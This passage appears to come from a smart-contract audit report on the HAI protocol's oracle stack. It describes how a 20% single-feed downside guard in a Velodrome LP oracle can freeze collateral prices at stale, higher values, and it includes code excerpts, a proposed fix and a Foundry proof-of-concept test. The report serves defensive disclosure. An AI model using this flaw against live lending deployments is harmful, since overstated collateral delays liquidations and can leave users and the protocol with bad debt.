Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
A hard revert on large downside moves in volatile single-feed Velodrome LP oracles blocks pessimistic price updates and prevents the delayed oracle from advancing to an invalid state when the rewarded upkeep path is used. Collateral can remain priced against stale higher values instead of being marked down or invalidated during legitimate market declines.

### Description
The `PessimisticVeloSingleOracle` contract applies a 20% daily downside limit in `_validateSingleFeedDailyLowDecrease()` for volatile single-feed pools, where only one asset has a Chainlink feed. When a legitimate market move or sustained TWAP shift in the unfed asset exceeds this threshold, `_updatePrice()` reverts with `SingleFeedDailyLowDecreaseTooLarge` instead of recording the lower daily low. Without a successful update, `lastPriceUpdateTime` does not advance. Once `maxPessimisticPriceAge` elapses, `_getAdjustedPrice()` reverts with `PessimisticPriceStale()` when called with the pessimistic flag.

The `AbstractVeloVaultRelayer.getResultWithValidity()` catches that revert and returns `(0, false)`. For a collateral wired as `AbstractVeloVaultRelayer -> DelayedOracle -> OracleRelayer`, the rewarded keeper flow calls `OracleJob.workUpdateCollateralPrice()`, which attempts to refresh both the vault relayer's cached share price and then calls `DelayedOracle.updateResult()`. When `updateResult()` returns `false`, `OracleJob` reverts with `OracleJob_InvalidPrice` before invoking `OracleRelayer.updateCollateralPrice()`.

This revert rolls back the delayed oracle's state transition. Although `DelayedOracle.updateResult()` internally sets `_nextFeed.isValid = false`, the transaction rollback prevents that change from being committed. The delayed oracle continues serving its previous valid higher price, and the SAFE Engine never receives a zero or invalid collateral price for the affected type. The system remains in this state until either the LP oracle self-heals after a skipped reference day or an operator manually advances the delayed oracle across two full delay intervals, bypassing the `OracleJob` keeper path.

### Impact Explanation
For collateral stacks using a volatile single-feed `PessimisticVeloSingleOracle` behind the vault-relayer and delayed-oracle architecture, a >20% downside move in the unfed asset can prevent new pessimistic lows and leave the delayed oracle serving its previous higher valid price. This delays liquidation repricing for the affected collateral type and can increase bad-debt risk during market stress. The stale state is not permanent: the LP oracle can recover pricing after skipping an entire day, and direct manual calls to `DelayedOracle.updateResult()` and then `OracleRelayer.updateCollateralPrice()` can eventually invalidate the collateral price after two delay intervals.

### Likelihood Explanation
The configuration is narrow: a volatile single-feed pessimistic LP oracle behind the vault-relayer and delayed-oracle stack, with routine operators using `OracleJob` as the upkeep path. A >20% sustained move in the unfed leg is plausible for thin-liquidity assets that lack Chainlink feeds, and the PoC demonstrates a real trigger without admin abuse. Repository evidence does not show a clearly active vulnerable HAI collateral deployment today, and any user can eventually bypass `OracleJob` by manually advancing `DelayedOracle` across two delay intervals and then refreshing `OracleRelayer`.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:440-505](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L440-L505), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:617-633](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L617-L633)

</summary>

```solidity
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);
    if (currentPrice == 0) {
      revert InvalidLpPrice();
    }

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    bool isFirstUpdate = dailyUpdates[day] == 0;
    dailyUpdates[day] += 1;
    lastPriceUpdateTime = block.timestamp;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (isFirstUpdate || currentPrice < todaysLow) {
      _validateSingleFeedDailyLowDecrease(currentPrice, day, todaysLow);
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }

  /* ========== HELPER VIEW FUNCTIONS ========== */

  // since this is called on every check for pricing, a potential liquidator could manipulate the price downward to liquidate a user

  // adjust our reported pool price as needed for 48-hour lows and hard upper/lower limits
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    uint256 sequencerStartedAt = _checkSequencerUpAndGracePeriodOver();
    if (lastPriceUpdateTime <= sequencerStartedAt) {
      revert NoPostSequencerRecoveryPriceUpdate();
    }
    if (block.timestamp - lastPriceUpdateTime > maxPessimisticPriceAge) {
      revert PessimisticPriceStale();
    }

    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      if (day == 0) {
        revert NoRecentPriceUpdates();
      }
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    _requirePopulatedPessimisticWindow(day);

    adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day]);

    if (day > 0 && dailyUpdates[day - 1] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 1]);
    }

    if (useThreeDayLow && day > 1 && dailyUpdates[day - 2] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 2]);
    }

    if (adjustedPrice == 0) {
      revert NoValidPriceUpdates();
    }
  }

... [lines 506-616 truncated]

  function _validateSingleFeedDailyLowDecrease(uint256 _currentPrice, uint256 _day, uint256 _todaysLow) internal view {
    if (stable || !_isSingleFeed()) return;

    uint256 referencePrice;
    if (_todaysLow > 0) {
      referencePrice = _todaysLow;
    } else if (_day > 0 && _hasValidDailyLow(_day - 1)) {
      referencePrice = dailyLow[_day - 1];
    }

    if (referencePrice == 0) return;

    uint256 minimumPrice =
      FixedPointMathLib.mulDivDownFullPrecision(referencePrice, BPS - MAX_SINGLE_FEED_DAILY_LOW_DECREASE_BPS, BPS);
    if (_currentPrice < minimumPrice) {
      revert SingleFeedDailyLowDecreaseTooLarge();
    }
```
</details>

  - `_updatePrice()`
  - `_getAdjustedPrice()`
  - `_validateSingleFeedDailyLowDecrease()`

<details>
<summary>

[src/contracts/oracles/AbstractVeloVaultRelayer.sol:61-80](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L61-L80)

</summary>

```solidity
  /// @inheritdoc IBaseOracle
  function getResultWithValidity() external view returns (uint256 _result, bool _validity) {
    try veloLpOracle.getCurrentPoolPrice(true) returns (uint256 _veloLpPrice) {
      if (_veloLpPrice == 0) return (0, false);

      _result = _calculatePriceValue(_veloLpPrice);
      _validity = _result > 0;
    } catch {
      return (0, false);
    }
  }
  /// @inheritdoc IBaseOracle

  function read() external view returns (uint256 _result) {
    return _getPriceValue(veloLpOracle.getCurrentPoolPrice(true));
  }

  /// @inheritdoc IAbstractVeloVaultRelayer
  function updatePricePerFullShare() external returns (bool _updated) {
    return _updatePricePerFullShare();
```
</details>

  - `getResultWithValidity()`
  - `read()`
  - `updatePricePerFullShare()`

<details>
<summary>

[src/contracts/jobs/OracleJob.sol:64-76](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/jobs/OracleJob.sol#L64-L76)

</summary>

```solidity
  function workUpdateCollateralPrice(bytes32 _cType) external reward {
    if (!shouldWorkUpdateCollateralPrice) revert NotWorkable();

    IDelayedOracle _delayedOracle = IDelayedOracle(address(oracleRelayer.cParams(_cType).oracle));
    (bool _success, bytes memory _returnData) =
      address(_delayedOracle).staticcall(abi.encodeCall(IDelayedOracle.priceSource, ()));
    if (_success && _returnData.length >= 32) {
      address _priceSource = abi.decode(_returnData, (address));
      address(_priceSource).call(abi.encodeCall(IAbstractVeloVaultRelayer.updatePricePerFullShare, ()));
    }
    if (!_delayedOracle.updateResult()) revert OracleJob_InvalidPrice();

    oracleRelayer.updateCollateralPrice(_cType);
```
</details>

  - `workUpdateCollateralPrice()`

<details>
<summary>

[src/contracts/oracles/DelayedOracle.sol:58-88](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/DelayedOracle.sol#L58-L88)

</summary>

```solidity
  function updateResult() external returns (bool _success) {
    // Read the price from the median
    (uint256 _priceFeedValue, bool _hasValidValue) = _getPriceSourceResult();

    // Check if the delay to set the new feed passed
    if (!_delayHasElapsed()) {
      // If it hasn't passed, check if the upcoming feed is valid
      // in the case that it is not valid we check if we can fetch a new valid feed to replace it.
      if (!_nextFeed.isValid) {
        // Check if the newly fetched feed is valid
        if (_hasValidValue) {
          // Store the new next Feed
          _nextFeed = Feed(_priceFeedValue, _hasValidValue);
          lastUpdateTime = block.timestamp;
        }

        return _hasValidValue;
      }

      revert DelayedOracle_DelayHasNotElapsed();
    }

    // Update state
    _currentFeed = _nextFeed;
    _nextFeed = Feed(_priceFeedValue, _hasValidValue);
    lastUpdateTime = block.timestamp;

    // Emit event
    emit UpdateResult(_currentFeed.value, lastUpdateTime);

    return _hasValidValue;
```
</details>

  - `updateResult()`

<details>
<summary>

[src/contracts/OracleRelayer.sol:121-130](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/OracleRelayer.sol#L121-L130)

</summary>

```solidity
  function updateCollateralPrice(bytes32 _cType) external whenEnabled {
    (uint256 _priceFeedValue, bool _hasValidValue) = _cParams[_cType].oracle.getResultWithValidity();
    uint256 _updatedRedemptionPrice = _getRedemptionPrice();

    uint256 _safetyPrice =
      _hasValidValue ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].safetyCRatio) : 0;

    uint256 _liquidationPrice = _hasValidValue
      ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].liquidationCRatio)
      : 0;
```
</details>

  - `updateCollateralPrice()`

### Recommendation
Remove the hard revert on large downside moves in volatile single-feed mode within `_validateSingleFeedDailyLowDecrease()`. Either record the lower daily low regardless of magnitude or transition the oracle to an explicit invalid/distressed state that allows pessimistic pricing to continue advancing instead of preserving stale higher values. If a manipulation-detection signal is desired, emit an event or set a flag without blocking the state update.

Separately, modify `OracleJob.workUpdateCollateralPrice()` so a `false` return from `DelayedOracle.updateResult()` does not cause the entire transaction to revert. Allow the delayed oracle to queue and later promote invalid data, then proceed to call `OracleRelayer.updateCollateralPrice()` so that stale higher prices do not remain live in the SAFE Engine. This preserves fail-closed behavior while letting the oracle stack progress toward invalidation during legitimate downside moves.

```solidity
function workUpdateCollateralPrice(bytes32 _cType) external reward {
  if (!shouldWorkUpdateCollateralPrice) revert NotWorkable();

  IDelayedOracle _delayedOracle = IDelayedOracle(address(oracleRelayer.cParams(_cType).oracle));
  (bool _success, bytes memory _returnData) =
    address(_delayedOracle).staticcall(abi.encodeCall(IDelayedOracle.priceSource, ()));
  if (_success && _returnData.length >= 32) {
    address _priceSource = abi.decode(_returnData, (address));
    address(_priceSource).call(abi.encodeCall(IAbstractVeloVaultRelayer.updatePricePerFullShare, ()));
  }
  
  // Allow the delayed oracle to advance even if the result is invalid
  _delayedOracle.updateResult();

  oracleRelayer.updateCollateralPrice(_cType);
}
```

### Proof-of-Concept
<details>
<summary>`test/poc/SingleFeedDownsideClampFreeze.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PoCBase, MockVeloPool, MockChainlinkFeed} from './PoC.t.sol';

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {AbstractVeloVaultRelayer} from '@contracts/oracles/AbstractVeloVaultRelayer.sol';
import {DelayedOracle} from '@contracts/oracles/DelayedOracle.sol';
import {OracleRelayer} from '@contracts/OracleRelayer.sol';
import {OracleJob} from '@contracts/jobs/OracleJob.sol';

import {IBaseOracle} from '@interfaces/oracles/IBaseOracle.sol';
import {IOracleRelayer} from '@interfaces/IOracleRelayer.sol';
import {IOracleJob} from '@interfaces/jobs/IOracleJob.sol';
import {IVeloPool} from '@interfaces/external/IVeloPool.sol';
import {IPessimisticVeloLpOracle} from '@interfaces/external/IPessimisticVeloLpOracle.sol';

import {OracleForTest} from '@test/mocks/OracleForTest.sol';
import {RAY} from '@libraries/Math.sol';

contract FreshMockVeloPool is MockVeloPool {
  constructor(address t0, address t1, bool stable_, uint256 dec0, uint256 dec1) MockVeloPool(t0, t1, stable_, dec0, dec1) {}

  function setFreshConstantObservations(uint256 _reserve0, uint256 _reserve1, uint256 _count) external {
    delete _observations;
    reserve0 = _reserve0;
    reserve1 = _reserve1;

    uint256 firstTimestamp = block.timestamp - ((_count - 1) * 30 minutes);

    for (uint256 i = 0; i < _count; ++i) {
      uint256 timestamp = firstTimestamp + (i * 30 minutes);
      _observations.push(
        Observation({
          timestamp: timestamp,
          reserve0Cumulative: _reserve0 * i * 30 minutes,
          reserve1Cumulative: _reserve1 * i * 30 minutes
        })
      );
    }
  }
}

contract FixedShareVeloVaultRelayer is AbstractVeloVaultRelayer {
  uint256 internal immutable _pricePerFullShare;

  constructor(
    IVeloPool _veloPool,
    IPessimisticVeloLpOracle _veloLpOracle,
    uint256 __pricePerFullShare
  ) AbstractVeloVaultRelayer(_veloPool, _veloLpOracle, 'PoC Velo Vault / USD') {
    _pricePerFullShare = __pricePerFullShare;
    _initializePricePerFullShare();
  }

  function _getPricePerFullShare() internal view override returns (uint256 __pricePerFullShare) {
    return _pricePerFullShare;
  }
}

contract SafeEngineRecorder {
  bytes32 public lastCType;
  uint256 public lastSafetyPrice;
  uint256 public lastLiquidationPrice;
  uint256 public updates;

  function updateCollateralPrice(bytes32 _cType, uint256 _safetyPrice, uint256 _liquidationPrice) external {
    lastCType = _cType;
    lastSafetyPrice = _safetyPrice;
    lastLiquidationPrice = _liquidationPrice;
    ++updates;
  }
}

contract DummyPIDRateSetter {
  function updateRate() external {}
}

contract DummyStabilityFeeTreasury {
  function pullFunds(address, uint256) external {}
}

contract SingleFeedDownsideClampFreezePoC is PoCBase {
  bytes32 internal constant CTYPE = 'VELO-VAULT';

  uint96 internal constant FEED_HEARTBEAT = 1 hours;
  uint256 internal constant TEST_MAX_TWAP_OBSERVATION_INTERVAL = 1 hours;
  uint256 internal constant TEST_MAX_STABLE_PRICE_DEVIATION = 1.05e18;
  uint256 internal constant TEST_MAX_PESSIMISTIC_PRICE_AGE = 2 hours;
  uint256 internal constant DELAYED_ORACLE_DELAY = 1 hours;

  address internal constant TOKEN0 = address(0x1001);
  address internal constant TOKEN1 = address(0x1002);

  struct Scenario {
    FreshMockVeloPool pool;
    MockChainlinkFeed token0Feed;
    PessimisticVeloSingleOracle lpOracle;
    FixedShareVeloVaultRelayer vaultRelayer;
    DelayedOracle delayedOracle;
    OracleRelayer oracleRelayer;
    OracleJob oracleJob;
    SafeEngineRecorder safeEngine;
  }

  function _deployScenario() internal returns (Scenario memory s) {
    vm.warp(3 hours);
    _mockSequencerUp();

    s.pool = new FreshMockVeloPool(TOKEN0, TOKEN1, false, 1e18, 1e18);
    s.pool.setFreshConstantObservations(1e18, 1e18, POINTS + 1);

    s.token0Feed = _newFeed(200_000_000);
    s.lpOracle = new PessimisticVeloSingleOracle(
      address(s.pool),
      address(s.token0Feed),
      address(0),
      FEED_HEARTBEAT,
      FEED_HEARTBEAT,
      POINTS,
      TEST_MAX_TWAP_OBSERVATION_INTERVAL,
      TEST_MAX_STABLE_PRICE_DEVIATION,
      TEST_MAX_PESSIMISTIC_PRICE_AGE,
      address(this)
    );
    s.lpOracle.setOperator(address(this), true);
    s.lpOracle.updatePrice();

    s.vaultRelayer = new FixedShareVeloVaultRelayer(IVeloPool(address(s.pool)), IPessimisticVeloLpOracle(address(s.lpOracle)), 1e18);
    s.delayedOracle = new DelayedOracle(IBaseOracle(address(s.vaultRelayer)), DELAYED_ORACLE_DELAY);

    s.safeEngine = new SafeEngineRecorder();
    s.oracleRelayer = new OracleRelayer(
      address(s.safeEngine),
      IBaseOracle(address(new OracleForTest(RAY))),
      IOracleRelayer.OracleRelayerParams({redemptionRateUpperBound: RAY * 1e18, redemptionRateLowerBound: 1})
    );
    s.oracleRelayer.initializeCollateralType(
      CTYPE,
      abi.encode(
        IOracleRelayer.OracleRelayerCollateralParams({
          oracle: IBaseOracle(address(s.delayedOracle)),
          safetyCRatio: RAY,
          liquidationCRatio: RAY
        })
      )
    );

    s.oracleJob = new OracleJob(
      address(s.oracleRelayer), address(new DummyPIDRateSetter()), address(new DummyStabilityFeeTreasury()), 1
    );

    vm.warp(block.timestamp + DELAYED_ORACLE_DELAY);
    s.oracleJob.workUpdateCollateralPrice(CTYPE);
  }

  function test_poc_oracleJobRevertKeepsStaleCollateralPriceLive() public {
    Scenario memory s = _deployScenario();

    uint256 initialLpPrice = s.lpOracle.getCurrentPoolPrice(true);
    assertEq(initialLpPrice, 400_000_000);

    (uint256 delayedPriceBefore, bool delayedValidBefore) = s.delayedOracle.getResultWithValidity();
    assertTrue(delayedValidBefore);

    uint256 staleSafetyPrice = s.safeEngine.lastSafetyPrice();
    assertGt(staleSafetyPrice, 0);

    s.pool.setFreshConstantObservations(0.79e18, 1e18, POINTS + 1);

    uint256 liveLpPrice = s.lpOracle.getCurrentPoolPrice(false);
    uint256 liveVaultPrice = liveLpPrice * 1e10;
    assertLt(liveLpPrice, initialLpPrice);
    assertLt(liveVaultPrice, delayedPriceBefore);

    vm.expectRevert(PessimisticVeloSingleOracle.SingleFeedDailyLowDecreaseTooLarge.selector);
    s.lpOracle.updatePrice();

    assertEq(s.lpOracle.getCurrentPoolPrice(true), initialLpPrice);

    vm.warp(block.timestamp + TEST_MAX_PESSIMISTIC_PRICE_AGE + 1);

    vm.expectRevert(IOracleJob.OracleJob_InvalidPrice.selector);
    s.oracleJob.workUpdateCollateralPrice(CTYPE);

    (uint256 delayedPriceAfter, bool delayedValidAfter) = s.delayedOracle.getResultWithValidity();
    assertTrue(delayedValidAfter);
    assertEq(delayedPriceAfter, delayedPriceBefore);
    assertEq(s.safeEngine.lastSafetyPrice(), staleSafetyPrice);
    assertGt(delayedPriceAfter, liveVaultPrice);

    vm.expectRevert(PessimisticVeloSingleOracle.PessimisticPriceStale.selector);
    s.lpOracle.getCurrentPoolPrice(true);
  }

  function test_poc_manualDelayedOracleCallsCanEventuallyInvalidateTheStalePrice() public {
    Scenario memory s = _deployScenario();

    s.pool.setFreshConstantObservations(0.79e18, 1e18, POINTS + 1);

    vm.expectRevert(PessimisticVeloSingleOracle.SingleFeedDailyLowDecreaseTooLarge.selector);
    s.lpOracle.updatePrice();

    vm.warp(block.timestamp + TEST_MAX_PESSIMISTIC_PRICE_AGE + 1);

    bool success = s.delayedOracle.updateResult();
    assertFalse(success);

    (, bool currentValid) = s.delayedOracle.getResultWithValidity();
    (, bool nextValid) = s.delayedOracle.getNextResultWithValidity();
    assertTrue(currentValid);
    assertFalse(nextValid);

    vm.warp(block.timestamp + DELAYED_ORACLE_DELAY);

    success = s.delayedOracle.updateResult();
    assertFalse(success);

    (, currentValid) = s.delayedOracle.getResultWithValidity();
    assertFalse(currentValid);

    s.oracleRelayer.updateCollateralPrice(CTYPE);

    assertEq(s.safeEngine.lastSafetyPrice(), 0);
    assertEq(s.safeEngine.lastLiquidationPrice(), 0);
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/SingleFeedDownsideClampFreeze.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates two concrete effects in the real oracle stack:

1. A legitimate >20% downside move in a volatile single-feed pool causes `PessimisticVeloSingleOracle.updatePrice()` to revert with `SingleFeedDailyLowDecreaseTooLarge`, preventing a new pessimistic low from being recorded.

2. After the oracle becomes stale, the default upkeep path `OracleJob.workUpdateCollateralPrice()` reverts with `OracleJob_InvalidPrice` before the delayed oracle can progress its invalid-feed state. As a result, `DelayedOracle` keeps serving the previous valid higher price and `OracleRelayer` keeps the old collateral price live instead of moving toward invalidation/zero pricing.

The second PoC test shows the documented manual workaround: direct calls to `DelayedOracle.updateResult()` across two delay intervals eventually invalidate the delayed oracle, after which `OracleRelayer.updateCollateralPrice()` pushes zero prices downstream.

<a id="l-21-single-feed-crash-guard-can-preserve-an-overstated-pessimistic-lp-price-after-a-sharp-drop"></a>

## <span style="color:#3b82f6; font-weight:700;">L-21</span> Single-feed crash guard can preserve an overstated pessimistic LP price after a sharp drop

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=4548221b-7a46-4433-9dbe-fa9c18107f77)

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The single-feed decrease guard in `PessimisticVeloSingleOracle` rejects downward price updates larger than 20%, preventing legitimate market corrections from updating the cached daily low. When a volatile single-feed pool experiences a sharp decline, `updatePrice()` reverts and leaves `getCurrentPoolPrice(true)` returning the previous higher cached value, which downstream relayers consume as collateral pricing.

### Description
The oracle's `_updatePrice()` function records the lower of the current fair-reserve price or the existing daily low for each day. For volatile pools with exactly one Chainlink feed, `_validateSingleFeedDailyLowDecrease()` enforces a 20% downward cap on any new daily low relative to either today's previously recorded low or yesterday's final low. This guard exists to prevent manipulation of the pessimistic cached price.

However, the guard does not distinguish between manipulated drops and legitimate market moves. Once a daily low is established via `dailyLow[day] = currentPrice` in `src/contracts/oracles/PessimisticVeloSingleOracle.sol:456`, any subsequent update attempt that would write a price more than 20% below that reference triggers `SingleFeedDailyLowDecreaseTooLarge()` and reverts. The daily low remains unchanged, `lastPriceUpdateTime` is not refreshed, and `_getAdjustedPrice()` continues returning the stale higher cached value until either a fresh update eventually succeeds or `maxPessimisticPriceAge` expires the cache.

During this window, `getCurrentPoolPrice(true)` reads the pessimistic path via `_getAdjustedPrice()`, which returns `dailyLow[day]` from the most recent valid update. Because the guard blocked the legitimate downward correction, the pessimistic price remains materially above the live fair-reserve price returned by `getCurrentPoolPrice(false)`. Downstream vault relayers read `getCurrentPoolPrice(true)` directly to value collateral, so affected LP tokens are overvalued during the period the guard holds the cache above market.

The overvaluation is bounded by `_capVolatileSingleFeedPrice()`, which limits single-feed volatile pricing to twice the known-side reserve value per unit of total supply, and by `maxPessimisticPriceAge`, which eventually forces pessimistic reads to revert if no fresh successful update arrives. If `useThreeDayLow` is enabled, `_requirePopulatedPessimisticWindow()` further constrains the cache by requiring valid daily lows for the current day and the two preceding days.

### Impact Explanation
Downstream systems that consume `getCurrentPoolPrice(true)` see an overstated collateral value after a sharp market drop in single-feed volatile pools. This can delay liquidations or permit excess borrowing against the affected LP token, potentially leading to bad debt if the cached high price is maintained long enough. The harm is bounded because the single-feed cap prevents arbitrary overvaluation and the stale cache eventually expires without successful updates, but the pessimistic price no longer provides the intended conservative lower bound during the period the guard blocks legitimate corrections.

### Likelihood Explanation
The issue is limited to volatile pools with exactly one Chainlink feed and requires a real market drop exceeding 20% or an adversary capable of manipulating pool state around operator-controlled updates. Operators are the only accounts authorized to call `updatePrice()`, so an attacker cannot directly write an inflated first update without influencing the measured pricing inputs at the time an honest operator transaction executes. If three-day mode is enabled, maintaining a usable pessimistic window becomes more constrained because a full valid three-day history must exist.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:440-458](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L440-L458)

</summary>

```solidity
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);
    if (currentPrice == 0) {
      revert InvalidLpPrice();
    }

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    bool isFirstUpdate = dailyUpdates[day] == 0;
    dailyUpdates[day] += 1;
    lastPriceUpdateTime = block.timestamp;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (isFirstUpdate || currentPrice < todaysLow) {
      _validateSingleFeedDailyLowDecrease(currentPrice, day, todaysLow);
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
```
</details>

  - `_updatePrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:467-505](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L467-L505)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    uint256 sequencerStartedAt = _checkSequencerUpAndGracePeriodOver();
    if (lastPriceUpdateTime <= sequencerStartedAt) {
      revert NoPostSequencerRecoveryPriceUpdate();
    }
    if (block.timestamp - lastPriceUpdateTime > maxPessimisticPriceAge) {
      revert PessimisticPriceStale();
    }

    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      if (day == 0) {
        revert NoRecentPriceUpdates();
      }
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    _requirePopulatedPessimisticWindow(day);

    adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day]);

    if (day > 0 && dailyUpdates[day - 1] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 1]);
    }

    if (useThreeDayLow && day > 1 && dailyUpdates[day - 2] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 2]);
    }

    if (adjustedPrice == 0) {
      revert NoValidPriceUpdates();
    }
  }
```
</details>

  - `_getAdjustedPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:526-571](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L526-L571)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = _normalizeReserve(reserve0, decimals0);
    reserve1 = _normalizeReserve(reserve1, decimals1);

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      _validateStablePriceDeviation(price0, price1);
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = _getVolatileGeometricMean(reserve0, reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      uint256 totalSupply = poolContract.totalSupply();
      fairReservesPricing = FixedPointMathLib.mulDivDownFullPrecision(2 * p, k, totalSupply) / 1e8;
      fairReservesPricing =
        _capVolatileSingleFeedPrice(fairReservesPricing, totalSupply, reserve0, reserve1, price0, price1);
    }
  }

  function _capVolatileSingleFeedPrice(
    uint256 _lpPrice,
    uint256 _totalSupply,
    uint256 _reserve0,
    uint256 _reserve1,
    uint256 _price0,
    uint256 _price1
  ) internal view returns (uint256 cappedPrice) {
    cappedPrice = _lpPrice;

    if (token0Feed != address(0) && token1Feed == address(0)) {
      uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve0, _price0, _totalSupply);
      cappedPrice = _lpPrice > cap ? cap : _lpPrice;
    } else if (token1Feed != address(0) && token0Feed == address(0)) {
      uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve1, _price1, _totalSupply);
      cappedPrice = _lpPrice > cap ? cap : _lpPrice;
    }
  }
```
</details>

  - `_getFairReservesPricing()`
  - `_capVolatileSingleFeedPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:606-615](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L606-L615)

</summary>

```solidity
  function _requirePopulatedPessimisticWindow(uint256 _day) internal view {
    if (!useThreeDayLow) return;
    if (_day < 2 || !_hasValidDailyLow(_day) || !_hasValidDailyLow(_day - 1) || !_hasValidDailyLow(_day - 2)) {
      revert PessimisticPriceWindowNotReady();
    }
  }

  function _hasValidDailyLow(uint256 _day) internal view returns (bool _valid) {
    _valid = dailyUpdates[_day] > 0 && dailyLow[_day] > 0;
  }
```
</details>

  - `_hasValidDailyLow()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:617-634](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L617-L634)

</summary>

```solidity
  function _validateSingleFeedDailyLowDecrease(uint256 _currentPrice, uint256 _day, uint256 _todaysLow) internal view {
    if (stable || !_isSingleFeed()) return;

    uint256 referencePrice;
    if (_todaysLow > 0) {
      referencePrice = _todaysLow;
    } else if (_day > 0 && _hasValidDailyLow(_day - 1)) {
      referencePrice = dailyLow[_day - 1];
    }

    if (referencePrice == 0) return;

    uint256 minimumPrice =
      FixedPointMathLib.mulDivDownFullPrecision(referencePrice, BPS - MAX_SINGLE_FEED_DAILY_LOW_DECREASE_BPS, BPS);
    if (_currentPrice < minimumPrice) {
      revert SingleFeedDailyLowDecreaseTooLarge();
    }
  }
```
</details>

  - `_validateSingleFeedDailyLowDecrease()`

### Recommendation
